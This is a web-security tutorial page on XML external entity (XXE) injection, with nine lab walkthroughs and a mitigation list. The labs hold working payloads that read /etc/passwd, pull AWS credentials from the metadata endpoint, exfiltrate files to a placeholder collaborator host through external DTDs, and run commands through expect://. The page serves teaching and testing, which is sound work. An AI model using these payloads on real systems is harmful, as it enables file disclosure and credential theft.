[Home](../README.md) / [Web security](README.md) / Injection

# XML injection and XXE

| Reference | Details |
|---|---|
| **Summary** | An XML parser processes external entities supplied by the attacker. |
| **Impact** | Disclosure of server files, SSRF and denial of service. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-611](https://cwe.mitre.org/data/definitions/611.html), [CWE-91](https://cwe.mitre.org/data/definitions/91.html) |
| **OWASP Top 10 (2025)** | A02 Security Misconfiguration |
| **Where to test** | XML and SOAP requests, SVG and Office uploads, SAML, `Content-Type` changes |
| **Tools** | Burp Suite, Collaborator |
| **Remediation** | Disable external entities and DTD processing in the XML parser. |
| **Practice** | 9 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [XML basics](#xml-basics) · [Labs](#labs) · [Additional test locations](#additional-test-locations) · [Mitigation](#mitigation)

## Description

**XML injection** changes the XML an app processes, to alter its behaviour or read data. The best-known form is **XML external entity (XXE) injection**: the attacker's XML tells the parser to load a file or an address.

## Impact

- Disclosure of server files, including passwords and keys.
- Requests to internal systems (SSRF).
- Theft of cloud credentials.
- Very large or nested XML can crash the service.
- Command execution in rare configurations.

## XML basics

- **XML** stores and transfers data in tags, in a tree structure. JSON has replaced it in many places.
- **Entities** are placeholders. For example, `&lt;` stands for `<`.
- A **DTD** describes the structure of a document. It is declared with `DOCTYPE`.
- **Custom entities** are defined in the DTD.
- **External entities** load their value from a file or URL using the `SYSTEM` keyword.

**XML injection** changes the XML an app processes, to alter its behaviour or read data.

## Labs

Select a lab to open its steps.

Most of these labs use the **Check stock** request, which sends this XML:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck><productId>381</productId><storeId>1</storeId></stockCheck>
```

<details>
<summary><b>Lab 1: Read files</b></summary>

**Goal:** Read `/etc/passwd`.

**Method:** An external entity refers to a local file, and its content appears where the response reflects the input.

**Steps**

1. Click **Check stock** and send the request to Repeater.
2. Add a `DOCTYPE` line and replace the product number with `&xxe;`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

3. The error "Invalid product ID" is followed by the file.

</details>

<details>
<summary><b>Lab 2: Reach internal systems (SSRF)</b></summary>

**Goal:** Steal the server's cloud key.

**Method:** The entity points to the AWS metadata address, which is reachable only from the server (SSRF).

**Steps**

1. Add this line and use `&xxe;` as the product ID:

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
```

2. The reply shows a folder name. Add it to the URL and send again.
3. Repeat until you reach:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/admin
```

4. The reply contains the `SecretAccessKey`.

</details>

<details>
<summary><b>Lab 3: Blind XXE with an external server</b></summary>

**Goal:** Prove XXE when nothing is shown.

**Method:** A lookup of the Collaborator domain confirms that the entity was processed.

**Steps**

1. Add this line and use `&xxe;` as the product ID:

```xml
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "http://YOUR-COLLABORATOR"> ]>
```

2. Poll **Collaborator**. DNS and HTTP requests confirm it.

</details>

<details>
<summary><b>Lab 4: Blind XXE with parameter entities</b></summary>

**Goal:** Do the same when normal entities are blocked.

**Method:** A parameter entity (`%`) is resolved inside the `DOCTYPE`, so no reflected value is required.

**Steps**

1. Add this line and leave the rest unchanged:

```xml
<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "http://YOUR-COLLABORATOR"> %xxe; ]>
```

2. Poll **Collaborator**.

</details>

<details>
<summary><b>Lab 5: Send data to your server</b></summary>

**Goal:** Receive the contents of `/etc/hostname`.

**Method:** An external DTD reads the file and sends its content to the exploit server in a URL.

**Steps**

1. On the exploit server, host this DTD:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://YOUR-COLLABORATOR/?x=%file;'>">
%eval;
%exfil;
```

2. Copy its URL and add this to the stock check:

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
```

3. Poll **Collaborator**. The HTTP request contains the file after `?x=`.

**What each part does:** `file` holds the contents, `eval` creates `exfil`, and `exfil` visits the URL.

</details>

<details>
<summary><b>Lab 6: Read data through an error message</b></summary>

**Goal:** Read `/etc/passwd` from an error.

**Method:** The file content is used as the name of a non-existent file, so the error message discloses it.

**Steps**

1. Host this DTD:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

2. Load it from the stock check, as in the previous lab.
3. Read the file in the error message.

</details>

<details>
<summary><b>Lab 7: Reuse a DTD already on the server</b></summary>

**Goal:** Read `/etc/passwd` when outgoing connections are blocked.

**Method:** A DTD that already exists on the server is loaded, and one of its entities is redefined to trigger the error.

**Steps**

1. Add this to the stock check:

```xml
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```

2. Send it and read the file in the error.

**What each part does:** `local_dtd` loads the existing file, and `ISOamso` is an entity from it that you replace.

</details>

<details>
<summary><b>Lab 8: XInclude</b></summary>

**Goal:** Read `/etc/passwd` when you control only one value.

**Method:** The input is placed inside a server-side XML document. A `DOCTYPE` cannot be added, but XInclude is processed.

**Steps**

1. Send the **Check stock** request to Repeater. The body is not XML.
2. Replace the product ID with this, URL-encoded:

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

3. The error contains the file.

**SOAP** is an XML message with an envelope, a header and a body. It can run over HTTP or SMTP.

</details>

<details>
<summary><b>Lab 9: XXE through an image upload</b></summary>

**Goal:** Read the server's host name.

**Method:** SVG images are XML, and the server parses them when it creates the avatar.

**Steps**

1. Save this as `image.svg`:

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

2. Post a comment with it as your avatar.
3. Open the avatar. The host name is drawn in the image. Submit it.

</details>

## Additional test locations

- **Hidden XML:** try `%26entity;` in a normal value. "Entities are not allowed" shows that an XML parser is in use.
- **Changed content type:** some apps that expect form data also accept XML. Send both and compare:

```http
POST /action HTTP/1.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

foo=bar
```

```http
POST /action HTTP/1.0
Content-Type: text/xml
Content-Length: 52

<?xml version="1.0" encoding="UTF-8"?><foo>bar</foo>
```

- **Running commands:** rarely possible. PHP needs the `expect` extension:

```xml
<!ENTITY xxe SYSTEM "expect://id">
```

## Mitigation

- Disable external entities in the XML parser.
- Disable DTDs (`DOCTYPE`) completely if they are not needed.
- Validate XML input and reject external entity declarations.
- Use JSON where possible.
- Run the parser with the least privileges.
- Block unnecessary outgoing connections.
- Keep XML libraries updated.

---

Previous: [OS command injection](11-os-command-injection.md) | Next: [XPath injection](13-xpath-injection.md)
